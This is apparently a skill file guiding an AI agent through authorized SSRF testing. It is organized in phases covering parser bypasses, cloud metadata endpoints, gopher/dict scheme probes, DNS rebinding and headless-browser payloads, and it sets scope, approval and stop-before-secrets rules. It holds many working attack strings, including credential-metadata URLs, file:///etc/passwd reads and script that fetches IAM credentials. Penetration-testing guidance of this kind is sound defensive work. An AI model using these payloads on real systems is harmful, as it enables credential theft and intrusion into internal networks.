---
id: ssrf
name: Server-Side Request Forgery
description: "Internal reachability, URL-parser bypass, cloud metadata, gopher/TCP injection, DNS rebinding, blind SSRF and PDF/headless-browser SSRF chains."
aliases: [ssrf, server-side-request-forgery]
triggers: [ssrf, server side request forgery, callback, metadata, url fetch, dns rebinding, gopher, cloud metadata, blind ssrf]
route: ssrf
---

# Server-Side Request Forgery

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any internal port sweep / bulk fetcher > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop before reading secrets: metadata reachability proof is enough. -->
<!-- gopher->RCE, Redis/MySQL/Docker writes, PDF/headless exfil: explicit approval + non-prod only. -->

## When to use

A server fetches a URL, webhook, image, import, preview, screenshot, PDF, RSS/Atom
feed, OAuth redirect, or any user-supplied resource.

Also use when:

- A parameter contains a URL, hostname, IP, path, or redirect target.
- A feature renders user HTML in a headless browser / PDF generator.
- A webhook, callback, or "upload from URL" field exists.
- An XML/SVG import parses external entities.
- A proxy-chain header (`X-Forwarded-Host`, `X-Real-IP`) reaches a backend fetch.

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A unique Collaborator/Interactsh domain recorded in `notes/session-bootstrap.md`.
- A stable baseline request/response for the exact parameter (raw, timestamped).
- Stop condition written: first proof of server-side fetch (callback, timing,
  or reflected internal data), then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to port sweepers, `ffuf`, `nuclei`, custom SSRF fuzzers, `gopherus` batch runs.

## Phase 0 — Surface discovery

Parameters to test (list is not exhaustive):

```text
loc= url= path= endpoint= imageUrl= dest=
redirect= uri= callback= load= file= resource=
link= src= data= ref= webhook= feed=
next= return= target= host= site= domain=
```

Less obvious SSRF vectors:

- [ ] PDF/screenshot generation (URL to capture)
- [ ] Webhook configuration fields
- [ ] Import/export via URL (CSV, RSS/Atom)
- [ ] OAuth redirect URI (server-side fetch)
- [ ] `X-Forwarded-Host` / `X-Real-IP` in proxy chains
- [ ] XML DOCTYPE external entity (`file://`, `http://`)
- [ ] GraphQL `@link` directive (federation)
- [ ] `<link rel=preload>` parsed by headless renderer

## Phase 1 — First-pass confirmation (bounded)

```http
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/
http://[::1]/
http://127.1/
```

- [ ] Supply Collaborator/Interactsh URL; check for DNS + HTTP callback.
- [ ] If no callback: time-based test on open vs closed port (bounded).
- [ ] If response reflects content: check for internal page markers.
- [ ] If error messages differ: record "host not found" vs "connection refused" vs "timeout".
- [ ] Confirm the fetch came from the **server**, not the browser (User-Agent, source IP).

## Phase 2 — Host validation bypass families

| Validation type | Try |
| --- | --- |
| blocks `localhost` string | `127.0.0.1`, `127.1`, `[::1]`, `[::]` |
| blocks direct IP only | internal DNS name, decimal/octal/hex forms |
| allowlist by prefix | userinfo `evil.com@safe.com`, subdomain confusion, redirect chain |
| follows redirects | benign external URL redirecting to internal target |
| parses once, fetches twice | mixed encoding or DNS rebinding targets |

### Localhost variants

```text
127.0.0.1
127.1
127.0.1
127.000.000.001 # octal padding
0x7f000001 # hex
2130706433 # decimal
0177.0000.0000.0001 # octal
[::] # IPv6 loopback
[::1] # IPv6 loopback
[::ffff:127.0.0.1] # IPv4-mapped IPv6
```

### Metadata variants (169.254.169.254)

```text
169.254.169.254
2852039166 # decimal
0xa9fea9fe # hex
0251.0376.0251.0376 # octal
[::ffff:169.254.169.254] # IPv6
169.254.169.254.nip.io # rebinding service
```

### Private ranges

```text
10.0.0.0/8
172.16.0.0/12
192.168.0.0/16
fc00::/7 # IPv6 private
```

## Phase 3 — URL parser confusion (core bypass)

Different parsers disagree on the host. Test one variant at a time.

- [ ] `http://evil.com@safe.com/path` — userinfo vs host
- [ ] `http://evil.com#@safe.com/path` — fragment vs authority
- [ ] `http://trusted.com\@evil.com/` — backslash separator
- [ ] `http://trusted.com%00@evil.com/` — null byte truncation
- [ ] `http://evil.com%23@trusted.com/` — encoded fragment
- [ ] `http://[::ffff:7f00:1]/` — IPv6-mapped IPv4 localhost
- [ ] `http://0x7f.0x00.0x00.0x01/` — hex octets
- [ ] `http://0177.0.0.1/` — octal
- [ ] `http://safe.com:80@evil.com/` — port-in-userinfo
- [ ] `file:///etc/passwd` vs `file://evil.com/etc/passwd` — SMB on Windows
- [ ] CRLF in URL: `http://attacker.com/%0D%0AHost:%20169.254.169.254%0D%0A`
- [ ] Enclosed alphanumerics: `http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ`, `http://１２７．０．０．１`
- [ ] Open redirect chain: `http://trusted.com/redirect?url=http://169.254.169.254/...`
- [ ] URL shortener to internal target
- [ ] HTTPS → HTTP downgrade redirect

> Parser matrix (Python urllib/requests, Java URL/URI, PHP parse_url, Node url.parse vs WHATWG, Go net/url, cURL) is in `references/ssrf-parser-matrix.md`. Read it before choosing a payload.

## Phase 4 — Cloud metadata endpoints

<!-- Stop at the first reachable endpoint with a marker; do not dump credentials. -->

### AWS EC2 — IMDSv1 (no auth)

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
http://169.254.169.254/latest/dynamic/instance-identity/document
```

### AWS — IMDSv2 (token required)

```text
Step 1: PUT http://169.254.169.254/latest/api/token
Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
Step 2: GET http://169.254.169.254/latest/meta-data/
Header: X-aws-ec2-metadata-token: TOKEN
```

Only if the SSRF supports custom headers + method. Otherwise use DNS rebinding
(Phase 7) which hits from the instance's own network.

### AWS ECS / Lambda

```text
http://169.254.170.2/v2/credentials
file:///proc/self/environ # AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN
```

### GCP (header `Metadata-Flavor: Google`)

```text
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/?recursive=true
http://metadata.google.internal/computeMetadata/v1beta1/ # legacy, may skip header
http://169.254.169.254/computeMetadata/v1/ # alt IP
```

### Azure (header `Metadata: true`)

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/
http://169.254.130.1/ # Azure App Service
```

### Alibaba Cloud

```text
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Oracle Cloud (header `Authorization: Bearer Oracle`)

```text
http://169.254.169.254/opc/v1/instance/
http://169.254.169.254/opc/v2/instance/
```

### DigitalOcean

```text
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/user-data
```

### Kubernetes

```text
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
https://kubernetes.default.svc/api/v1/namespaces/default/secrets
http://NODE_IP:10255/pods # kubelet (often no auth)
http://NODE_IP:2379/v2/keys/ # etcd
```

### Hetzner / OpenStack

```text
http://169.254.169.254/hetzner/v1/metadata
http://169.254.169.254/openstack/latest/meta_data.json
```

## Phase 5 — Scheme attacks

- [ ] `file:///etc/passwd`, `file:///proc/self/environ`, `file:///proc/net/arp`, `file:///proc/net/tcp`
- [ ] `dict://127.0.0.1:6379/INFO` (Redis INFO via dict)
- [ ] `gopher://127.0.0.1:6379/_INFO%0d%0a` (Redis via gopher)
- [ ] `gopher://127.0.0.1:9200/` (Elasticsearch)
- [ ] `sftp://<collab>:11111/`, `ldap://<collab>:389/`, `ftp://<collab>/` (OOB network interactions)

## Phase 6 — Internal service reachability (bounded, read-only first)

<!-- Read-only proof first. Writes to Redis/MySQL/Docker require explicit approval + non-prod. -->

### Common ports worth a bounded check

```text
22 SSH 80 HTTP 443 HTTPS 3306 MySQL 5432 PostgreSQL
6379 Redis 9200 Elasticsearch 5984 CouchDB
2375 Docker daemon (critical) 4840 internal admin
8080/8443 internal HTTP 9000 Spring Boot actuator
10255 kubelet 2379 etcd 11211 Memcached
```

### Read-only probes

```text
http://127.0.0.1:2375/v1.24/containers/json # Docker list
http://127.0.0.1:9200/_cat/indices # Elasticsearch
http://127.0.0.1:9000/actuator # Spring Boot
http://127.0.0.1:9000/actuator/env
http://127.0.0.1:8080/admin
dict://127.0.0.1:6379/INFO # Redis INFO (read-only)
gopher://127.0.0.1:11211/_stats%0D%0A # Memcached stats
```

### Write/exploit paths (approval required)

- [ ] Redis → crontab / SSH keys / webshell — non-prod only
- [ ] MySQL no-auth query — non-prod only
- [ ] Docker create privileged container — non-prod only
- [ ] FastCGI/PHP-FPM via gopher — non-prod only
- [ ] SMTP send — only to your own mailbox, marker only

## Phase 7 — DNS rebinding

- [ ] Use `rbndr.us`: `http://7f000001.01020304.rbndr.us/` (alternates 127.0.0.1 and 1.2.3.4)
- [ ] Or `singularity` (nccgroup) for controlled rebinding
- [ ] TTL=0 to force re-resolution on every request
- [ ] Confirm the app resolves DNS twice (check → fetch); single-resolution apps are immune
- [ ] Bypass for IMDSv2: rebinding hits from the instance's own network → no `X-Forwarded-For`
- [ ] K8s CVE-2020-8562 bypass pattern (DNS rebinding past the IP-block fix)

## Phase 8 — PDF / screenshot / headless-browser SSRF

<!-- Test on content you own. No exfil of internal data beyond the marker. -->

### wkhtmltopdf

```html
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">
<style>@import url('http://169.254.169.254/latest/meta-data/');</style>
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
```

### WeasyPrint

```html
<link rel="attachment" href="file:///etc/passwd">
<style>@font-face{font-family:'x';src:url('http://169.254.169.254/latest/meta-data/');}</style>
```

### Chrome Headless / Puppeteer

```html
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<script>fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(t=>document.body.innerText=t);</script>
<script>var ws=new WebSocket('ws://127.0.0.1:6379');ws.onopen=function(){document.title='open'};ws.onerror=function(){document.title='closed'};</script>
```

### PhantomJS (legacy)

```js
page.open('http://169.254.169.254/latest/meta-data/', function(){console.log(page.content);phantom.exit();});
```

### User-Agent fingerprints

```text
wkhtmltopdf, wkhtmltoimage, HeadlessChrome, PhantomJS, WeasyPrint,
Puppeteer (same as HeadlessChrome).
```

## Phase 9 — Blind SSRF

- [ ] Collaborator/Interactsh: DNS + HTTP callback from the server.
- [ ] Timing: open vs closed internal port (bounded, repeated twice).
- [ ] Error analysis: host-not-found vs connection-refused vs timeout.
- [ ] Webhook abuse: configure the app's own webhook to your Collaborator.
- [ ] DNS-only callback: use rebinding or OOB DNS for blind channels.

## Phase 10 — Chaining

| Observation | Pivot |
| --- | --- |
| Metadata reachable | cloud credential escalation (read-only proof) |
| Internal HTTP admin reachable | `403-bypass`, `auth-session-testing` |
| Docker API reachable | container escape (non-prod only) |
| Redis reachable | gopher write (non-prod only) |
| File scheme works | `path-traversal-lfi` |
| PDF renderer | `file-upload` (HTML upload), `xss` |
| XML import | `xxe` |
| Internal API responses reflected | `api-testing` |

## High-value signals

- Server-side callback observed (DNS + HTTP) from a unique token.
- Cloud metadata reachable (marker only, not the credential).
- Internal admin or service mesh reachable.
- Response body reflected back to the attacker.
- SSRF chains to a file read or RCE primitive.
- Parser confusion bypasses an allowlist.
- Redirect from allow-listed host reaches internal target.

## Evidence

- Unique callback token, UTC timestamp, source IP, User-Agent.
- Raw request that triggered the fetch.
- Proof the fetch came from the server (not the browser): source IP in target
  network, User-Agent of the server, callback correlation.
- Redacted response if internal data is reachable (marker + first 6 chars only).
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Callback caused by the browser, not the server (check source IP + UA).
- The target only fetches from an allow-listed CDN and ignores user URL.
- DNS resolution occurs but no HTTP request is made (DNS-only, no fetch).
- Shared Collaborator hit from an unrelated scan (no unique token correlation).
- 169.254.169.254 reachable but returns a generic error page (no metadata).
- URL shortener callback but the app never followed the redirect.
- Time-based difference explained by cache, jitter, or rate limiting.
- Headless renderer executes but `--disable-network` / CSP blocks the fetch.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `server_side_callback`, `metadata_reachable`,
  `parser_confusion_bypass`, `redirect_chain_reach`, `dns_rebinding_reach`,
  `blind_timing_differential`, `pdf_renderer_fetch`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` (Ten-question FP gate) before any report.
- Stop before reading secrets; a metadata reachability proof is enough.
- gopher→RCE, Redis/MySQL/Docker writes, PDF/headless exfil: explicit approval + non-prod only.
- No high-volume internal port sweeps; bounded + logged + watchdog.

## Reporting

Describe the fetch primitive, the reachable network boundary (loopback, private
range, metadata, internal service), and the maximum impact demonstrated. Include
the unique callback token, timestamp, source IP, and the raw trigger request.
Recommend allow-lists, egress controls, IMDSv2 enforcement, metadata hardening,
DNS pinning, and disable of dangerous URL schemes.
